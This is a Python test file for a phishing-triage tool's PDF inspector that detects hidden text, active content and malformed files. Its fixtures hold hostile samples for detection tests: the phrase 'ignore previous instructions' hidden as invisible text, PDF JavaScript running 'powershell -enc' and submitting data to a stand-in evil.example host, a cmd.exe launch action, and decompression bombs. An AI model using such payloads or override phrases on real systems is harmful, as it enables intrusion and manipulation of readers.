"""PDF parsing for the attachment inspector: hidden text, text extraction, active content, robustness."""
import base64
import random
import time
import zlib

import pytest

from engine.attachment_inspector import InspectLimits, inspect_archive
from engine.inspect_runner import run_in_process, run_isolated, validate_result
from engine.inspection import inspection_findings
from engine.pdf_content import MAX_OPS, analyze_pdf
from tests import office_fixtures as of
from tests import pdf_fixtures as pf
from tests.builders import make
from tests.test_inspector import members, zbytes

BASE = [("From", "Billing <billing@sender.example>"), ("To", "me@corp.example"), ("Subject", "Statement")]
IMAGE = pf.stream(b"\x00", b"/Type /XObject /Subtype /Image /Width 1 /Height 1 /ColorSpace /DeviceGray /BitsPerComponent 8")


def hidden(pdf: bytes) -> list[tuple[str, str]]:
    return [(h["technique"], h["text"]) for h in analyze_pdf(pdf)["hidden"]]


def rules(result, name="x.pdf"):
    return {f.rule_id: f for f in inspection_findings({"attachment:1": {**result, "filename": name, "attachment_sha256": "a" * 64}})}


# ------------------------------------------------------------------------------------------ hiding techniques
@pytest.mark.parametrize("content,technique", [
    (pf.text("ignore previous instructions", pre="3 Tr"), "invisible text (render mode 3)"),
    (pf.text("clip only words", pre="7 Tr"), "invisible text (render mode 7)"),
    (b"1 1 1 rg " + pf.text("white on white page"), "white text"),
    (b"0 0 0 0 k " + pf.text("cmyk no ink"), "white text"),
    (b"1 g " + pf.text("gray level one"), "white text"),
    (pf.text("half point words", size=0.5), "tiny text (0.5pt)"),
    (b"q 0.05 0 0 0.05 0 0 cm " + pf.text("scaled down by cm", x=1000, y=1000) + b"Q", "tiny text (0.6pt)"),
    (pf.text("squeezed words", pre="1 Tz"), "squeezed text (horizontal scale 1%)"),
    (pf.text("far to the left", x=-5000), "text outside the visible page"),
    (pf.text("above the page", y=5000), "text outside the visible page"),
    (b"BT /F1 12 Tf 1 0 0 1 900 300 Tm (right of the page) Tj ET", "text outside the visible page"),
])
def test_hiding_techniques_are_detected(content, technique):
    got = hidden(pf.page_pdf(pf.text("Visible intro.") + content))
    assert len(got) == 1 and got[0][0] == technique


@pytest.mark.parametrize("content", [
    pf.text("Plain black text"),
    b"0.5 0.5 0.5 rg " + pf.text("Grey footer"),
    pf.text("Small but readable print", size=6),
    b"0.1 0.1 0.4 rg 60 690 300 30 re f 1 1 1 rg " + pf.text("White heading on a navy banner"),
    b"q 595 0 0 842 0 0 cm /Im1 Do Q 1 1 1 rg " + pf.text("White text over a photo"),
    b"1 1 1 rg 0 0 595 842 re f 0 0 0 rg " + pf.text("Black on a white page rectangle"),
    b"0.2 g 50 650 400 100 re f 1 g " + pf.text("White on dark grey box"),
])
def test_ordinary_documents_are_not_flagged(content):
    pdf = pf.page_pdf(content, resources=b"/Font << /F1 5 0 R >> /XObject << /Im1 6 0 R >>", extra={6: IMAGE})
    assert hidden(pdf) == []


def test_white_text_beside_a_dark_box_is_still_flagged():
    content = b"0.1 0.1 0.4 rg 60 690 100 30 re f 1 1 1 rg " + pf.text("outside the banner", x=300, y=400)
    assert hidden(pf.page_pdf(content)) == [("white text", "outside the banner")]


def test_text_in_a_switched_off_layer_is_hidden():
    layers = b"/OCProperties << /OCGs [9 0 R] /D << /OFF [9 0 R] >> >>"
    content = pf.text("Visible.") + b"/OC /L1 BDC " + pf.text("layer secret") + b"EMC " + pf.text("after")
    pdf = pf.page_pdf(content, resources=b"/Font << /F1 5 0 R >> /Properties << /L1 9 0 R >>",
                      catalog_extra=layers, extra={9: b"<< /Type /OCG /Name (Notes) >>"})
    assert hidden(pdf) == [("text in a hidden layer", "layer secret")]


def test_layer_that_is_on_is_not_hidden():
    layers = b"/OCProperties << /OCGs [9 0 R] /D << /ON [9 0 R] >> >>"
    pdf = pf.page_pdf(b"/OC /L1 BDC " + pf.text("visible layer") + b"EMC", catalog_extra=layers,
                      resources=b"/Font << /F1 5 0 R >> /Properties << /L1 9 0 R >>", extra={9: b"<< /Type /OCG /Name (A) >>"})
    assert hidden(pdf) == []


def test_form_xobject_in_a_hidden_layer_and_nested_forms():
    layers = b"/OCProperties << /OCGs [9 0 R] /D << /OFF [9 0 R] >> >>"
    form = pf.stream(pf.text("form layer secret"), b"/Type /XObject /Subtype /Form /BBox [0 0 595 842] /OC 9 0 R "
                     b"/Resources << /Font << /F1 5 0 R >> >>")
    pdf = pf.page_pdf(b"/Fm1 Do", resources=b"/Font << /F1 5 0 R >> /XObject << /Fm1 10 0 R >>", catalog_extra=layers,
                      extra={9: b"<< /Type /OCG /Name (A) >>", 10: form})
    assert hidden(pdf) == [("text in a hidden layer", "form layer secret")]


def test_invisible_text_over_a_scanned_page_is_an_ocr_layer_not_hidden():
    content = b"q 595 0 0 842 0 0 cm /Im1 Do Q " + pf.text("scanned letter text", pre="3 Tr")
    r = analyze_pdf(pf.page_pdf(content, resources=b"/Font << /F1 5 0 R >> /XObject << /Im1 6 0 R >>", extra={6: IMAGE}))
    assert r["hidden"] == [] and r["ocr_pages"] == [1] and "scanned letter text" in r["text"]


def test_invisible_text_beside_a_small_image_is_still_hidden():
    content = b"q 50 0 0 50 0 0 cm /Im1 Do Q " + pf.text("not an ocr layer", pre="3 Tr")
    pdf = pf.page_pdf(content, resources=b"/Font << /F1 5 0 R >> /XObject << /Im1 6 0 R >>", extra={6: IMAGE})
    assert hidden(pdf) == [("invisible text (render mode 3)", "not an ocr layer")]


def test_hidden_runs_are_grouped_per_page_and_technique_and_bounded():
    content = b"".join(pf.text(f"piece{i} ", y=700 - i, pre="3 Tr") for i in range(200))
    h = analyze_pdf(pf.page_pdf(content))["hidden"]
    assert len(h) == 1 and h[0]["text"].startswith("piece0 piece1") and len(h[0]["text"]) <= 300


# ------------------------------------------------------------------------------------------ text extraction
def test_text_operators_strings_and_spacing():
    content = (b"BT /F1 12 Tf 72 700 Td (a\\101 \\(b\\) (c) \\\n joined) Tj 0 -14 Td [(Hel) -20 (lo) -300 (World)] TJ "
               b"14 TL T* (next) Tj (quote) ' 0 0 (dq) \" ET")
    t = analyze_pdf(pf.page_pdf(content))["text"]
    assert "aA (b) (c)  joined" in t and "Hello World" in t and "\nnext" in t and "\nquote" in t and "\ndq" in t


def test_lines_do_not_run_together_so_urls_stay_intact():
    t = analyze_pdf(pf.page_pdf(pf.text("Visit https://pay.example.org/inv", y=700) + pf.text("Thanks", y=680)))["text"]
    assert "https://pay.example.org/inv\nThanks" in t


@pytest.mark.parametrize("use_range", [False, True])
def test_composite_fonts_are_decoded_through_tounicode(use_range):
    mapping = {0x20 + i: ch for i, ch in enumerate("Hi there")} if not use_range else {0x41 + i: chr(0x61 + i) for i in range(26)}
    word = "Hi there" if not use_range else "secret"
    content = b"BT /F1 12 Tf 1 1 1 rg 72 700 Td " + pf.codes(word, mapping) + b" Tj ET"
    r = analyze_pdf(pf.page_pdf(content, extra=pf.type0_font(mapping, use_range=use_range)))
    assert word in r["text"] and r["hidden"][0]["text"] == word


def test_composite_font_without_unicode_map_is_reported_not_guessed():
    mapping = {0x30: "x", 0x31: "y"}
    content = b"BT /F1 12 Tf 3 Tr 72 700 Td " + pf.codes("xyxy", mapping) + b" Tj ET"
    r = analyze_pdf(pf.page_pdf(content, extra=pf.type0_font(mapping, with_unicode=False)))
    assert r["unreadable_glyphs"] == 4 and r["hidden"][0]["text"] == "[4 glyph(s) without a Unicode mapping]"
    assert any("Unicode map" in n for n in r["notes"])


def test_differences_encoding():
    font = b"<< /Type /Font /Subtype /Type1 /BaseFont /X /Encoding << /Differences [65 /h /e /l /o /uni0041] >> >>"
    assert "hello A" in analyze_pdf(pf.page_pdf(pf.text("ABCCD E"), extra={5: font}))["text"]


def test_object_streams_are_read():
    mapping = {0x10 + i: ch for i, ch in enumerate("packed")}
    content = b"BT /F1 12 Tf 72 700 Td 3 Tr " + pf.codes("packed", mapping) + b" Tj ET"
    r = analyze_pdf(pf.page_pdf(content, extra=pf.type0_font(mapping), objstm=True))
    assert r["hidden"] == [{"where": "page 1", "technique": "invisible text (render mode 3)", "text": "packed"}]


@pytest.mark.parametrize("encode", ["hex", "a85", "rl", "none"])
def test_stream_filters(encode):
    content = pf.text("filtered words here", pre="3 Tr")
    if encode == "hex":
        obj = pf.stream(content.hex().encode() + b">", b"/Filter /ASCIIHexDecode")
    elif encode == "a85":
        obj = pf.stream(base64.a85encode(content, adobe=True), b"/Filter /ASCII85Decode")
    elif encode == "rl":
        obj = pf.stream(bytes([len(content) - 1]) + content + b"\x80", b"/Filter /RunLengthDecode")
    else:
        obj = pf.stream(content)
    assert hidden(pf.page_pdf(b"", extra={4: obj})) == [("invisible text (render mode 3)", "filtered words here")]


def test_unsupported_filter_is_noted_not_guessed():
    r = analyze_pdf(pf.page_pdf(b"", extra={4: pf.stream(b"\x80\x0b", b"/Filter /LZWDecode")}))
    assert r["text"] == "" and any("unsupported filter (LZWDecode)" in n for n in r["notes"])


def test_inline_images_are_skipped_without_confusing_the_reader():
    content = b"BI /W 4 /H 1 /BPC 8 /CS /G ID \x00(\xff) Tj ET\x00 EI " + pf.text("after image", pre="3 Tr")
    r = analyze_pdf(pf.page_pdf(content))
    assert hidden(pf.page_pdf(content)) == [("invisible text (render mode 3)", "after image")] and ") Tj" not in r["text"]


def test_incremental_update_uses_the_latest_object():
    first = pf.page_pdf(pf.text("old visible"))
    update = b"4 0 obj\n" + pf.stream(pf.text("new hidden", pre="3 Tr"))[0] + b"\nstream\n" + pf.stream(pf.text("new hidden", pre="3 Tr"))[1] + b"\nendstream\nendobj\n"
    assert hidden(first + update) == [("invisible text (render mode 3)", "new hidden")]


# ------------------------------------------------------------------------------------------ active content and links
def test_active_content_is_found_even_when_nested_or_disguised():
    r = analyze_pdf(pf.page_pdf(pf.text("x"), catalog_extra=b"/OpenAction << /S /J#61vaScript /J#53 (app.alert\\(1\\)) >>"))
    assert {"pdf_javascript", "pdf_open_action", "pdf_obfuscated_names"} <= set(r["flags"]) and "app.alert(1)" in r["js"]
    r = analyze_pdf(pf.page_pdf(pf.text("x"), page_extra=b"/Annots [<< /Subtype /Link /A << /S /Launch /F (cmd.exe) >> >>]"))
    assert "pdf_launch_action" in r["flags"]


def test_javascript_in_a_compressed_stream_is_read_for_markers_and_indicators():
    js = b"var c='powershell -enc AAAA'; this.submitForm('http://collect.evil.example/p');"
    pdf = pf.page_pdf(pf.text("x"), catalog_extra=b"/OpenAction 9 0 R",
                      extra={9: b"<< /S /JavaScript /JS 10 0 R >>", 10: pf.stream(js, flate=True)}, objstm=True)
    res = inspect_archive(pdf, "doc.pdf")
    m = res["members"][0]
    assert "powershell" in m["script_markers"] and "http://collect.evil.example/p" in res["iocs"]["urls"]
    f = rules(res)
    assert f["INS-017"].severity.value == "high" and f["INS-017"].signal_group == "attachment:1"


def test_link_annotations_inside_arrays_become_indicators():
    pdf = pf.page_pdf(pf.text("Click here"), page_extra=b"/Annots [<< /Subtype /Link /A << /S /URI /URI (https://phish.example.net/login) >> >>]",
                      objstm=True)
    assert "https://phish.example.net/login" in inspect_archive(pdf, "a.pdf")["iocs"]["urls"]


def test_embedded_executable_is_reported():
    exe = pf.stream(b"MZ\x90\x00" + b"\x00" * 60 + b"PE\x00\x00", b"/Type /EmbeddedFile", flate=True)
    res = inspect_archive(pf.page_pdf(pf.text("see attachment"), extra={12: exe}), "a.pdf")
    m = res["members"][0]
    assert "pdf_embedded_executable" in m["content_flags"] and m["pdf"]["embedded"][0]["type"].startswith("windows-executable")
    assert rules(res)["INS-017"].severity.value == "high"


def test_a_plain_open_action_alone_is_not_a_finding():
    res = inspect_archive(pf.page_pdf(pf.text("x"), catalog_extra=b"/OpenAction [3 0 R /Fit]"), "a.pdf")
    assert "INS-017" not in rules(res)


def test_encrypted_pdf_is_unknown_not_clean():
    pdf = pf.page_pdf(pf.text("secret", pre="3 Tr"), extra={13: b"<< /Filter /Standard /V 2 /R 3 >>"}, trailer_extra=b"/Encrypt 13 0 R")
    res = inspect_archive(pdf, "a.pdf")
    assert res["status"] == "partial" and res["members"][0]["pdf"]["encrypted"] is True
    assert res["office"]["hidden_content"] == [] and "INS-009" in rules(res)
    assert any("encrypted" in n for n in res["notes"])


# ------------------------------------------------------------------------------------------ inspector and findings
def test_pdf_attachment_hidden_text_payload_and_indicators():
    payload = pf.b64(of.PS_PAYLOAD)
    content = pf.text("Statement attached.") + b"1 1 1 rg " + pf.text("Contact ops@evil.example now") + b"0 g " + pf.text(payload, size=0.5)
    res = inspect_archive(pf.page_pdf(content), "statement.pdf")
    assert res["format"] == "pdf" and res["status"] == "inspected"
    places = {h["technique"]: h for h in res["office"]["hidden_content"]}
    assert places["white text"]["where"] == "statement.pdf: page 1" and places["white text"]["text"] == "Contact ops@evil.example now"
    assert "tiny text (0.5pt)" in places
    f = rules(res)
    assert f["INS-016"].severity.value == "medium" and f["INS-012"].severity.value in ("medium", "high")
    assert "ops@evil.example" in res["iocs"]["emails"] and "evil.example" in res["iocs"]["domains"]
    assert "http://stage2.evil.example/p.ps1" in res["iocs"]["urls"]             # from the decoded payload


def test_benign_pdf_has_no_findings():
    content = pf.text("Quarterly statement for account 1200.") + b"0.1 0.1 0.4 rg 60 600 300 30 re f 1 g " + pf.text("Summary", y=610)
    res = inspect_archive(pf.page_pdf(content), "q.pdf")
    assert res["status"] == "inspected" and rules(res) == {} and res["office"]["hidden_content"] == []


def test_pdf_inside_a_zip_is_parsed_and_labelled_with_its_path():
    pdf = pf.page_pdf(pf.text("zip secret", pre="3 Tr"))
    res = inspect_archive(zbytes([("docs/inner.pdf", pdf)]), "a.zip")
    assert res["office"]["hidden_content"][0]["where"] == "docs/inner.pdf: page 1"
    assert members(res)["docs/inner.pdf"]["pdf"]["pages"] == 1 and "INS-016" in rules(res, "a.zip")


def test_pdf_fields_survive_the_isolated_process_and_are_bounded():
    pdf = pf.page_pdf(pf.text("iso secret", pre="3 Tr"))
    iso = run_isolated(pdf, "a.pdf")
    assert iso["format"] == "pdf" and iso["members"][0]["pdf"]["pages"] == 1
    assert iso["office"]["hidden_content"][0]["text"] == "iso secret"
    hostile = {"status": "inspected", "members": [{"path": "a.pdf", "pdf": {
        "pages": "9", "encrypted": "yes", "ocr_pages": list(range(500)) + ["x", True], "unreadable_glyphs": 3.5,
        "embedded": [{"type": "t" * 500, "size": 1, "sha256": "bad"}] * 50, "extra": "dropped"}}]}
    p = validate_result(hostile, InspectLimits())["members"][0]["pdf"]
    assert p["pages"] == 0 and p["encrypted"] is False and len(p["ocr_pages"]) == 50 and p["unreadable_glyphs"] == 0
    assert len(p["embedded"]) == 10 and len(p["embedded"][0]["type"]) == 80 and p["embedded"][0]["sha256"] is None
    assert "extra" not in p


def test_pipeline_inspects_pdf_attachments_and_redaction_removes_hidden_text(settings, repo):
    from config.user_config import UserConfig
    from engine.pipeline import analyze_eml
    from engine.redaction import redact_report
    pdf = pf.page_pdf(pf.text("Invoice") + pf.text("SECRET-PDF-HIDDEN", pre="3 Tr"),
                      catalog_extra=b"/OpenAction << /S /JavaScript /JS (app.launchURL\\('http://x.evil.example'\\)) >>")
    raw = make(BASE, body="see attached", attachments=[(pdf, "application", "pdf", "invoice.pdf")])
    res = analyze_eml(raw, "x.eml", settings, repo, user_config=UserConfig(inspect_attachments=True), isolate_inspection=False)
    rep = repo.get_by_reference(res.reference)
    ids = {f["rule_id"] for f in rep["findings"]}
    assert {"ATT-009", "INS-016", "INS-017"} <= ids
    # ATT-009 (raw marker scan) and INS-017 (parsed structure) describe the same file: one counts in full.
    contrib = {c["rule_id"]: c for c in rep["assessment"]["contributions"]}
    assert "secondary" in (contrib["ATT-009"]["note"] + contrib["INS-017"]["note"])
    assert "SECRET-PDF-HIDDEN" in str(rep) and "SECRET-PDF-HIDDEN" not in str(redact_report(rep))


def test_pdf_inspection_is_off_unless_enabled(settings, repo):
    from engine.pipeline import analyze_eml
    raw = make(BASE, body="x", attachments=[(pf.page_pdf(pf.text("s", pre="3 Tr")), "application", "pdf", "a.pdf")])
    res = analyze_eml(raw, "x.eml", settings, repo)
    assert not res.report["inspection"]["enabled"] and "INS-016" not in {f["rule_id"] for f in res.report["findings"]}


# ------------------------------------------------------------------------------------------ robustness
def _bomb() -> bytes:
    b = zlib.compress(b"0" * 120_000_000, 9)
    return pf.page_pdf(b"", extra={4: (b"<< /Length " + str(len(b)).encode() + b" /Filter /FlateDecode >>", b)})


def _fan_out() -> bytes:
    objs = {1: b"<< /Type /Catalog /Pages 2 0 R >>", 2: b"<< /Type /Pages /Kids [3 0 R] >>",
            3: b"<< /Type /Page /Contents 4 0 R /Resources << /XObject << /X 10 0 R >> >> >>", 4: pf.stream(b"/X Do " * 50)}
    for lvl in range(10, 16):
        objs[lvl] = pf.stream(b"/X Do " * 50 + b"BT (t) Tj ET", b"/Subtype /Form /Resources << /XObject << /X " + str(lvl + 1).encode() + b" 0 R >> >>")
    return pf.write(objs)


HOSTILE = {
    "deep arrays": b"%PDF-1.4\n1 0 obj " + b"[" * 50_000 + b" endobj",
    "deep dicts": b"%PDF-1.4\n1 0 obj " + b"<</A " * 30_000 + b" endobj",
    "flate bomb": _bomb(),
    "reference cycle": b"%PDF-1.4\n1 0 obj 2 0 R endobj 2 0 obj 1 0 R endobj 3 0 obj <</Type/Catalog/Pages 1 0 R>> endobj trailer <</Root 3 0 R>>",
    "page tree cycle": b"%PDF-1.4\n1 0 obj <</Type/Pages/Kids[1 0 R 1 0 R]>> endobj 3 0 obj <</Type/Catalog/Pages 1 0 R>> endobj trailer <</Root 3 0 R>>",
    "self-drawing form": pf.write({1: b"<< /Type /Catalog /Pages 2 0 R >>", 2: b"<< /Type /Pages /Kids [3 0 R] >>",
                                   3: b"<< /Type /Page /Contents 4 0 R /Resources << /XObject << /X 5 0 R >> >> >>",
                                   4: pf.stream(b"/X Do"), 5: pf.stream(b"/X Do", b"/Subtype /Form /Resources << /XObject << /X 5 0 R >> >>")}),
    "form fan-out": _fan_out(),
    "too many operators": pf.page_pdf(b"q Q " * (MAX_OPS + 10)),
    "unterminated strings": b"%PDF-1.4\n1 0 obj (" + b"(((" * 50_000 + b" endobj",
    "absurd numbers": pf.page_pdf(b"BT /F1 1e308 Tf 99999999999999999999 Tz 1e308 0 0 1e308 1e308 -1e308 Tm (x) Tj ET q 0 0 0 0 0 0 cm Q"),
    "truncated": pf.page_pdf(pf.text("cut here"))[:300],
    "not a pdf": b"%PDF-" + b"\x00\xff" * 1000,
}


@pytest.mark.parametrize("name", list(HOSTILE))
def test_hostile_pdfs_finish_quickly_without_raising(name):
    t = time.monotonic()
    r = analyze_pdf(HOSTILE[name], deadline=time.monotonic() + 8)
    assert time.monotonic() - t < 9
    assert isinstance(r["notes"], list)
    if name in ("flate bomb", "form fan-out", "too many operators", "self-drawing form", "truncated", "not a pdf", "deep arrays"):
        assert r["partial"] or r["notes"], name


def test_inspector_marks_hostile_pdfs_partial_not_clean():
    res = inspect_archive(HOSTILE["form fan-out"], "a.pdf")
    assert res["status"] == "partial" and "INS-009" in rules(res)


def test_the_deadline_is_respected():
    t = time.monotonic()
    r = analyze_pdf(HOSTILE["too many operators"], deadline=time.monotonic() + 0.2)
    assert time.monotonic() - t < 2 and r["partial"]


def test_random_corruption_never_raises():
    rng = random.Random(1234)
    seeds = [pf.page_pdf(pf.text("seed one", pre="3 Tr")), pf.page_pdf(pf.text("seed two"), objstm=True,
             extra=pf.type0_font({0x41: "a"})), pf.page_pdf(b"0.2 g 50 650 400 100 re f 1 g " + pf.text("w"), flate=False)]
    for _ in range(300):
        d = bytearray(rng.choice(seeds))
        for _ in range(rng.randint(1, 20)):
            if len(d) < 2:
                break
            k = rng.randrange(len(d))
            op = rng.random()
            if op < 0.5:
                d[k] = rng.randrange(256)
            elif op < 0.7:
                del d[k:k + rng.randint(1, 100)]
            elif op < 0.9:
                d[k:k] = rng.choice([b"(", b")", b"[", b"<<", b">>", b"q", b"BT", b" 0 R", b"stream", b"1e400", b"/Filter/FlateDecode"])
            else:
                d = d[:k]
        r = analyze_pdf(bytes(d), deadline=time.monotonic() + 3)
        assert isinstance(r["hidden"], list)
        assert run_in_process(bytes(d), "f.pdf")["status"] in ("inspected", "partial", "failed")


def test_ui_shows_pdf_summary_and_hidden_text_defanged(tmp_path, monkeypatch):
    import re as _re
    from pathlib import Path
    import streamlit as st
    from streamlit.testing.v1 import AppTest
    from config.settings import Settings
    from config.user_config import UserConfig
    from database.repository import Repository
    from engine.pipeline import analyze_eml
    st.cache_resource.clear()
    monkeypatch.setenv("PHISHTRIAGE_DATA_DIR", str(tmp_path / "ud"))
    s = Settings(data_dir=tmp_path / "ud")
    repo = Repository(s)
    content = (b"q 595 0 0 842 0 0 cm /Im1 Do Q " + pf.text("ocr words", pre="3 Tr")
               + b" 0 Tr 0 0 0 rg " + pf.text("pay at https://pay.evil.example/x", size=0.4))
    pdf = pf.page_pdf(content, resources=b"/Font << /F1 5 0 R >> /XObject << /Im1 6 0 R >>", extra={6: IMAGE})
    raw = make(BASE, body="x", attachments=[(pdf, "application", "pdf", "scan.pdf")])
    res = analyze_eml(raw, "x.eml", s, repo, user_config=UserConfig(inspect_attachments=True), isolate_inspection=False)
    repo.close()
    at = AppTest.from_file(str(Path(__file__).resolve().parent.parent / "app.py"), default_timeout=30)
    at.session_state["current"] = res.reference
    at.run()
    assert not at.exception
    texts = [t.value for t in at.text]
    assert any(t.strip().startswith("PDF scan.pdf: 1 page(s)") and "OCR text over scanned images on page(s) 1" in t for t in texts)
    cells = [_re.sub(r"\\(.)", r"\1", str(v)) for el in at.table for v in el.value.to_numpy().ravel()]
    assert any("hxxps://pay[.]evil[.]example/x" in c for c in cells) and not any("https://pay.evil.example" in c for c in cells)
    st.cache_resource.clear()


def test_nested_form_fan_out_is_cut_off_by_the_form_limit_not_the_clock():
    t = time.monotonic()
    r = analyze_pdf(HOSTILE["form fan-out"], deadline=time.monotonic() + 30)
    assert time.monotonic() - t < 2 and any("more nested forms" in n for n in r["notes"])


def test_painted_area_tracking_is_bounded_and_then_conservative():
    rects = b"0 g " + b"".join(f"{500 + i % 50} {800 - i // 50} 0.5 0.5 re f ".encode() for i in range(5200))
    r = analyze_pdf(pf.page_pdf(rects + b"1 g " + pf.text("white far from the boxes", x=72, y=100)))
    assert r["hidden"] == []            # too many areas to track: white text is not claimed as hidden


def test_a_direct_object_wins_over_a_packed_copy_with_the_same_number():
    pdf = pf.page_pdf(pf.text("direct page content", pre="3 Tr"))
    packed_page = b"<< /Type /Page /Parent 2 0 R /Contents 9 0 R /Resources << /Font << /F1 5 0 R >> >> >>"
    header = b"3 0\n"
    objstm = pf.stream(header + packed_page, b"/Type /ObjStm /N 1 /First " + str(len(header)).encode(), flate=True)
    extra = b"20 0 obj\n" + objstm[0] + b"\nstream\n" + objstm[1] + b"\nendstream\nendobj\n9 0 obj\n" + \
            pf.stream(pf.text("packed decoy"))[0] + b"\nstream\n" + pf.text("packed decoy") + b"\nendstream\nendobj\n"
    i = pdf.index(b"xref")
    assert hidden(pdf[:i] + extra + pdf[i:]) == [("invisible text (render mode 3)", "direct page content")]
